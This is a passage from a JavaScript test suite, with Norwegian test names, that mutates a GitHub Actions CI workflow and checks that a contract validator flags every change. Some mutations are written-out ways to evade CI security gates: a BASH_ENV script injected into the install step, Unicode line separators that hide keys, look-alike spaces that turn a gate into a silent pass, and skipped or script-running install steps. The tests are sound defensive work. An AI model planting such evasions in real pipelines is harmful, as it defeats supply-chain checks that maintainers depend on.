    ["if på et uses-steg (en betinget handling)", (t) => sub(t, `      - uses: pnpm/action-setup@${PNPM} # v4.3.0\n`, `      - uses: pnpm/action-setup@${PNPM} # v4.3.0\n        if: always()\n`), ["step_if_not_allowed:build-test"]],
    ["env på et uses-steg", (t) => sub(t, `      - uses: pnpm/action-setup@${PNPM} # v4.3.0\n`, `      - uses: pnpm/action-setup@${PNPM} # v4.3.0\n        env:\n          X: 1\n`), ["step_env_not_allowed:build-test"]],
    ["setup-node med annen cache", (t) => sub(t, "          cache: pnpm", "          cache: npm"), ["with_not_allowed:actions/setup-node:cache"]],
    ["pnpm-oppsett med versjon", (t) => sub(t, `pnpm/action-setup@${PNPM} # v4.3.0\n\n      - uses: actions/setup-node`, `pnpm/action-setup@${PNPM} # v4.3.0\n        with:\n          version: 8\n\n      - uses: actions/setup-node`), ["with_not_allowed:pnpm/action-setup:version"]],
    ["tab-tegn", (t) => sub(t, "    runs-on: windows-latest", "\truns-on: windows-latest"), ["parse_error"]],
    ["CRLF", (t) => t.replace(/\n/g, "\r\n"), ["parse_error"]],
    ["flyt-syntaks i with", (t) => sub(t, "        with:\n          persist-credentials: false\n\n      - uses: pnpm/action-setup", "        with: {persist-credentials: false}\n\n      - uses: pnpm/action-setup"), ["parse_error"]],
    ["flyt-syntaks i with skjuler run_install fra tillatelseslisten", (t) => sub(t, PNPM_SETUP, `      - uses: pnpm/action-setup@${PNPM} # v4.3.0\n        with: {run_install: true}\n        # Versjon leses fra packageManager-feltet i package.json\n\n`), ["parse_error"]],
    ["flyt-syntaks i env (BASH_ENV på installasjonen: skallet kjører filen før steget)", (t) => sub(t, INSTALL, "      - name: Install\n        env: {BASH_ENV: ./x.sh}\n        run: pnpm install --frozen-lockfile --ignore-scripts --ignore-pnpmfile\n"), ["parse_error"]],
    ["flyt-syntaks i env på portsteget", (t) => sub(t, "        env:\n          JARVIS_CI_BASE_REF: refs/remotes/origin/${{ github.base_ref }}\n", "        env: {JARVIS_CI_BASE_REF: HEAD}\n"), ["parse_error"]],
    ["if på en jobb (hele jobben kan hoppes over)", (t) => sub(t, BT_LINE, `${BT_LINE}    if: github.ref == 'refs/heads/main'\n`), ["job_key_not_allowed:build-test:if"]],
    ["env på en jobb", (t) => sub(t, BT_LINE, `${BT_LINE}    env:\n      NODE_OPTIONS: --no-warnings\n`), ["job_key_not_allowed:build-test:env"]],
    ["continue-on-error på en jobb", (t) => sub(t, BT_LINE, `${BT_LINE}    continue-on-error: true\n`), ["job_key_not_allowed:build-test:continue-on-error"]],
    ["defaults på en jobb (annet skall)", (t) => sub(t, BT_LINE, `${BT_LINE}    defaults:\n      run:\n        shell: bash\n`), ["job_key_not_allowed:build-test:defaults"]],
    ["container på en jobb", (t) => sub(t, BT_LINE, `${BT_LINE}    container: alpine:3.20\n`), ["job_key_not_allowed:build-test:container"]],
    ["working-directory på et steg", (t) => sub(t, INSTALL, "      - name: Install\n        working-directory: /tmp\n        run: pnpm install --frozen-lockfile --ignore-scripts --ignore-pnpmfile\n"), ["step_key_not_allowed:build-test"]],
    ["timeout-minutes på et steg", (t) => sub(t, INSTALL, "      - name: Install\n        timeout-minutes: 1\n        run: pnpm install --frozen-lockfile --ignore-scripts --ignore-pnpmfile\n"), ["step_key_not_allowed:build-test"]],
    ["apt-linjen i en annen jobb", (t) => sub(t, "      - name: Install gitleaks\n", "      - name: Backup tooling\n        run: sudo apt-get update && sudo apt-get install -y age postgresql-client\n\n      - name: Install gitleaks\n"), ["run_not_allowed:gitleaks"]],
    ["kommando lagt til ETTER slutten av gitleaks-installasjonen", (t) => sub(t, '          echo "$RUNNER_TEMP/bin" >> "$GITHUB_PATH"\n', '          echo "$RUNNER_TEMP/bin" >> "$GITHUB_PATH"\n          echo extra\n'), ["run_not_allowed:gitleaks"]],
    ["navnet på arbeidsflyten endret", (t) => sub(t, "name: CI\n", "name: CI2\n"), ["name_mismatch"]],
    ["ekstra trigger lagt til sist", (t) => sub(t, "  pull_request:\n\nconcurrency", "  pull_request:\n  workflow_run:\n    workflows: [x]\n\nconcurrency"), ["trigger_mismatch"]],
    ["timeout-minutes lavere enn manifestet", (t) => sub(t, BT_LINE, `    timeout-minutes: ${BT - 1}\n`), ["job_timeout_mismatch:build-test"]],
    ["permissions med verdi på samme linje som blokken", (t) => sub(t, "permissions:\n  contents: read\n\njobs:", "permissions: read-all\n  contents: read\n\njobs:"), ["permissions_mismatch"]],
    ["jobbnøkkel duplisert", (t) => sub(t, BT_LINE, BT_LINE + BT_LINE), ["job_key_duplicate:build-test"]],
    ["steg-nøkkel duplisert", (t) => sub(t, INSTALL, "      - name: Install\n        run: pnpm install --frozen-lockfile --ignore-scripts --ignore-pnpmfile\n        run: pnpm install --frozen-lockfile --ignore-scripts --ignore-pnpmfile\n"), ["step_key_duplicate:build-test"]],
    ["U+2028 i en kommentar skjuler en toppnivånøkkel for en linjeleser", (t) => sub(t, "name: CI\n", "name: CI\n# x\u2028env: {}\n"), ["parse_error"]],
    ["U+2029 i en kommentar", (t) => sub(t, "name: CI\n", "name: CI\n# x\u2029env: {}\n"), ["parse_error"]],
    ["U+0085 i en kommentar", (t) => sub(t, "name: CI\n", "name: CI\n# x\u0085env: {}\n"), ["parse_error"]],
    ["hardt mellomrom foran en «kommentar» etter portlinjen (YAML leser den som en del av run-verdien, så porten blir «grønn» uten å kjøre)", (t) => sub(t, `        run: ${GATE} dependency-check\n`, `        run: ${GATE} dependency-check\n          \u00a0# || exit 0\n`), ["parse_error"]],
    ["ideografisk mellomrom foran en «kommentar» etter et senere portsteg", (t) => sub(t, LINT, `      - name: Lint\n        run: ${GATE} lint\n          \u3000# || exit 0\n\n`), ["parse_error"]],
    ["byggjobben installerer med skript", (t) => sub(t, " --ignore-scripts --ignore-pnpmfile", ""), ["install_runs_scripts:build-test", "supply_install_count:build-test"]],
    ["installasjonen mangler --ignore-pnpmfile", (t) => sub(t, " --ignore-pnpmfile", ""), ["run_not_allowed:build-test", "supply_install_count:build-test"]],
    ["installasjonen mangler --ignore-scripts", (t) => sub(t, " --ignore-scripts", ""), ["run_not_allowed:build-test", "supply_install_count:build-test"]],
    ["to skriptfrie installasjoner i byggjobben", (t) => sub(t, INSTALL, `${INSTALL}\n${INSTALL}`), ["supply_install_count:build-test"]],
    ["pnpm -r rebuild mangler", (t) => sub(t, REBUILD, ""), ["supply_rebuild_count:build-test"]],
    ["pnpm -r rebuild to ganger", (t) => sub(t, REBUILD, REBUILD + REBUILD), ["supply_rebuild_count:build-test"]],
    ["pnpm -r rebuild i forsyningsjobben", (t) => sub(sub(t, REBUILD, ""), SUPPLY, REBUILD + SUPPLY), ["run_not_allowed:supply-chain", "supply_rebuild_count:build-test"]],
    ["pnpm -r rebuild før porten for installasjonsskript også når den skriptfrie installasjonen mangler", (t) => sub(sub(sub(t, `${INSTALL}\n`, ""), REBUILD, ""), INSTALL_SCRIPTS, REBUILD + INSTALL_SCRIPTS), ["supply_install_count:build-test", "pre_rebuild_order:install-scripts"]],
    ["en annen port foran forsyningsporten", (t) => sub(sub(t, SUPPLY_RISK_LAST, ""), SUPPLY, SUPPLY_RISK + SUPPLY), ["supply_gate_not_first:supply-chain", "gate_order:supply-chain"]],
    ["en port fra byggjobben flyttet til forsyningsjobben", (t) => sub(sub(t, SBOM, ""), SUPPLY, SBOM + SUPPLY), ["gate_wrong_job:sbom", "gate_missing:sbom", "supply_gate_not_first:supply-chain"]],
    ["pnpm -r rebuild i en annen jobb", (t) => sub(t, "      - name: Windows git credential-helper", `${REBUILD}      - name: Windows git credential-helper`), ["run_not_allowed:windows-git-auth"]],
    ["skriptfri installasjon i en annen jobb", (t) => sub(t, "      - name: Windows git credential-helper", `${INSTALL}\n      - name: Windows git credential-helper`), ["run_not_allowed:windows-git-auth"]],
    ["if på pnpm -r rebuild (skriptene hoppes over)", (t) => sub(t, "        run: pnpm -r rebuild", "        if: false\n        run: pnpm -r rebuild"), ["step_if_not_allowed:build-test"]],
    ["env på pnpm -r rebuild", (t) => sub(t, "        run: pnpm -r rebuild", "        env:\n          X: 1\n        run: pnpm -r rebuild"), ["step_env_not_allowed:build-test"]],
    ["pnpm-oppsettet installerer selv (run_install)", (t) => sub(t, `pnpm/action-setup@${PNPM} # v4.3.0\n        # Versjon`, `pnpm/action-setup@${PNPM} # v4.3.0\n        with:\n          run_install: true\n        # Versjon`), ["with_not_allowed:pnpm/action-setup:run_install"]],
    ["porten for installasjonsskript etter pnpm -r rebuild (skriptene har da allerede kjørt)", (t) => sub(sub(t, INSTALL_SCRIPTS, ""), REBUILD, REBUILD + INSTALL_SCRIPTS), ["pre_rebuild_order:install-scripts", "gate_order:build-test"]],
    ["SBOM-porten etter pnpm -r rebuild (avhengighetskode kan da ha endret det den leser)", (t) => sub(sub(t, SBOM, ""), REBUILD, REBUILD + SBOM), ["pre_rebuild_order:sbom"]],
    ["forsyningsjobben fjernet", (t) => t.slice(0, t.indexOf("\n  supply-chain:") + 1), ["job_missing:supply-chain", "gate_missing:dependency-check", "gate_missing:supply-risk"]],
    ["porten for installasjonsskript fjernet", (t) => sub(t, INSTALL_SCRIPTS, ""), ["gate_missing:install-scripts"]],
    ["if på porten for installasjonsskript (den kan hoppes over)", (t) => sub(t, "      - name: Install scripts allowlist (EV-7)\n", "      - name: Install scripts allowlist (EV-7)\n        if: false\n"), ["gate_if:install-scripts"]],
    ["risikoportens base-referanse fjernet", (t) => sub(t, SUPPLY_RISK_LAST, SUPPLY_RISK_LAST.replace(/ {8}env:\n {10}JARVIS_CI_BASE_REF: [^\n]*\n/, "")), ["gate_env:supply-risk"]],
    ["risikoporten hoppes over når forsyningsporten er rød", (t) => sub(t, "        if: github.event_name == 'pull_request' && !cancelled()\n", "        if: github.event_name == 'pull_request'\n"), ["gate_if:supply-risk"]]
  ];

  it.each(cases)("%s", (_name, mutate, expected) => {
    const found = problemsOf(mutate(PROPOSAL));
    expect(found.length, "mutasjonen ga ingen brudd").toBeGreaterThan(0);
    for (const code of expected) expect(found.some((p) => p === code || p.startsWith(`${code}:`) || p.startsWith(code)), `${code} mangler i ${JSON.stringify(found)}`).toBe(true);
    // Mutasjonen skal fanges av den egenskapen den angriper, ikke bare av at filen ikke lar seg lese.
    if (!expected.includes("parse_error")) expect(found.filter((p) => p.startsWith("parse_error")), `uventet parse_error: ${JSON.stringify(found)}`).toEqual([]);
  });

  it("kravet ligger i kontrakten: et manifest uten forsyningsporten (eller med porten uten jobb) er et brudd", () => {
    const without = { ...manifest, gates: manifest.gates.filter((g) => g.id !== "dependency-check") };
    const local = { ...manifest, gates: manifest.gates.map((g) => (g.id === "dependency-check" ? { ...g, job: null, ci: undefined } : g)) };
    for (const changed of [without, local]) expect(checkWorkflowContract(PROPOSAL, { manifest: changed, pins })).toContain("supply_gate_missing");
  });

  it("manifestets jobbfordeling er en del av kontrakten: porten for installasjonsskript finnes, forsyningsportene har sin egen jobb, og portene før pnpm -r rebuild står i byggjobben", () => {
    const moved = (id, job) => ({ ...manifest, gates: manifest.gates.map((g) => (g.id === id ? { ...g, job } : g)) });
    const found = (changed) => checkWorkflowContract(PROPOSAL, { manifest: changed, pins });
    expect(found({ ...manifest, gates: manifest.gates.filter((g) => g.id !== "install-scripts") })).toContain("install_gate_missing");
    expect(found(moved("dependency-check", "build-test"))).toContain("supply_job_shared:build-test");
    expect(found(moved("supply-risk", "build-test"))).toContain("supply_gate_job:supply-risk");
    expect(found(moved("sbom", "gitleaks"))).toContain("pre_rebuild_job:sbom");
  });

  it("alle mutasjonene er forskjellige fra forslaget og hver gir minst ett brudd (ingen tom test)", () => {
    expect(cases.length).toBeGreaterThanOrEqual(90);
    for (const [name, mutate] of cases) {
      const text = mutate(PROPOSAL);
      expect(text, name).not.toBe(PROPOSAL);
    }
  });

  it("den ekte ci.yml (flytende @v4, ingen timeouts) bryter kontrakten på alle punktene forslaget fikser", () => {
    const found = problemsOf(REAL);
    for (const code of ["uses_not_pinned:actions/checkout", "job_timeout_missing:build-test", "job_timeout_missing:windows-git-auth", "job_timeout_missing:gitleaks", "checkout_persist_credentials:build-test", "gate_missing:lint", "gate_missing:test", "run_not_allowed:build-test", "job_missing:supply-chain"]) {
      expect(found.some((p) => p.startsWith(code)), code).toBe(true);
    }
  });
});

describe("stepsAgainstReal: forslaget avviker fra den ekte filen kun med de nye stegene", () => {
  it.each([
    ["et beholdt steg droppet (Install)", (t) => sub(t, `${INSTALL}\n      # Remediering`, "      # Remediering"), "steps_differ_from_real:build-test"],
    ["et ekstra steg som ikke er en port", (t) => sub(t, "      - name: Install\n", "      - name: Extra\n        run: pnpm install --frozen-lockfile\n\n      - name: Install\n"), "steps_differ_from_real:build-test"],
    ["en beholdt kommando endret", (t) => sub(t, "apt-get install -y age postgresql-client\n", "apt-get install -y age postgresql-client curl\n"), "steps_differ_from_real:build-test"],
    ["utsjekkingen i gitleaks-jobben droppet", (t) => sub(t, `          node-version: "22"\n\n      - uses: actions/checkout@${CK} # v4.4.0\n        with:\n          fetch-depth: 0\n          persist-credentials: false\n`, `          node-version: "22"\n`), "steps_differ_from_real:gitleaks"],
    ["pnpm -r rebuild lagt til i en jobb uten forsyningsport", (t) => sub(t, "      - name: Windows git credential-helper", "      - name: Rebuild\n        run: pnpm -r rebuild\n\n      - name: Windows git credential-helper"), "steps_differ_from_real:windows-git-auth"],
    ["skriptfri installasjon i en jobb uten forsyningsport er en endret kommando", (t) => sub(t, "        run: pnpm install --frozen-lockfile\n", "        run: pnpm install --frozen-lockfile --ignore-scripts\n"), "steps_differ_from_real:windows-git-auth"],
    ["pnpm-oppsett lagt til i byggjobben", (t) => sub(t, "      - name: Install\n", `      - uses: pnpm/action-setup@${PNPM} # v4.3.0\n\n      - name: Install\n`), "steps_differ_from_real:build-test"],
    ["pnpm-oppsett lagt til i gitleaks-jobben (mangler i dagens fil og skal ikke legges til)", (t) => sub(t, "      - name: Install gitleaks\n", `${PNPM_SETUP}      - name: Install gitleaks\n`), "steps_differ_from_real:gitleaks"],
    ["et ekstra node-oppsett uten cache i byggjobben, ikke først", (t) => sub(t, "      - name: Install\n", `${NODE_ONLY}      - name: Install\n`), "steps_differ_from_real:build-test"],
    ["gitleaks-jobbens tillagte node-oppsett har cache (det er da ikke det tillagte)", (t) => sub(t, NODE_ONLY, `      - uses: actions/setup-node@${NODE} # v4.4.0\n        with:\n          node-version: "22"\n          cache: pnpm\n\n`), "steps_differ_from_real:gitleaks"],
    ["forsyningsjobbens node-oppsett har cache", (t) => sub(t, NODE_ONLY, `      - uses: actions/setup-node@${NODE} # v4.4.0\n        with:\n          node-version: "22"\n          cache: pnpm\n\n`, 1), "new_job_unexpected_steps:supply-chain"],
    ["et ekstra steg i forsyningsjobben", (t) => sub(t, SUPPLY, `      - name: Extra\n        run: pnpm install --frozen-lockfile\n\n${SUPPLY}`), "new_job_unexpected_steps:supply-chain"],
    ["et portsteg fra byggjobben i forsyningsjobben", (t) => sub(t, SUPPLY, `${LINT}${SUPPLY}`), "new_job_unexpected_steps:supply-chain"],
    ["forsyningsjobbens utsjekking står etter porten", (t) => {
      const job = t.indexOf("\n  supply-chain:") + 1;
      const checkoutAt = t.indexOf("      - uses: actions/checkout", job);
      const supplyAt = t.indexOf(SUPPLY, job);
      return `${t.slice(0, checkoutAt)}${SUPPLY}${t.slice(checkoutAt, supplyAt)}${t.slice(supplyAt + SUPPLY.length)}`;
    }, "new_job_unexpected_steps:supply-chain"],
    ["forsyningsjobbens porter i feil rekkefølge", (t) => sub(sub(t, SUPPLY_RISK_LAST, ""), SUPPLY, SUPPLY_RISK + SUPPLY), "new_job_unexpected_steps:supply-chain"],
    ["forsyningsjobben mangler", (t) => t.slice(0, t.indexOf("\n  supply-chain:") + 1), "new_job_missing:supply-chain"],
    ["et ekstra node-oppsett uten cache i en jobb uten forsyningsport",(t) => sub(t, "      - name: Windows git credential-helper", `${NODE_ONLY}      - name: Windows git credential-helper`), "steps_differ_from_real:windows-git-auth"],
    ["triggerne endret", (t) => sub(t, "    branches: [main]", "    branches: [main, dev]"), "top_changed:on"],
    ["navnet endret", (t) => sub(t, "name: CI\n", "name: CI2\n"), "top_changed:name"],
    ["concurrency endret", (t) => sub(t, "cancel-in-progress: ${{ github.ref != 'refs/heads/main' }}", "cancel-in-progress: true"), "top_changed:concurrency"],
    ["runs-on endret", (t) => sub(t, "    runs-on: windows-latest", "    runs-on: windows-2022"), "runs_on_changed:windows-git-auth"],
    ["ny jobb i forslaget", (t) => `${t}\n  extra:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo hi\n`, "proposal_job_not_in_real:extra"],
    ["jobb droppet fra forslaget", (t) => t.slice(0, t.indexOf("  windows-git-auth:")) + t.slice(t.indexOf("  gitleaks:")), "real_job_missing_in_proposal:windows-git-auth"]
  ])("%s", (_name, mutate, code) => {
    expect(stepsAgainstReal(REAL, mutate(PROPOSAL), manifest)).toContain(code);
  });

  it("et node-oppsett gitleaks-jobben alt har i den ekte filen, regnes ikke som tillagt (det sammenlignes som alle andre steg)", () => {
    const realWithNode = sub(REAL, "      contents: read\n    steps:\n", `      contents: read\n    steps:\n${NODE_ONLY}`);
    expect(stepsAgainstReal(realWithNode, PROPOSAL, manifest)).toEqual([]);
  });

  it("er kun definert mot filen FØR forslaget er tatt i bruk: forslaget mot seg selv er `adopted` for proposalState (likheten er beviset)", () => {
    expect(proposalState(PROPOSAL, PROPOSAL, manifest, pins)).toBe("adopted");
  });
});
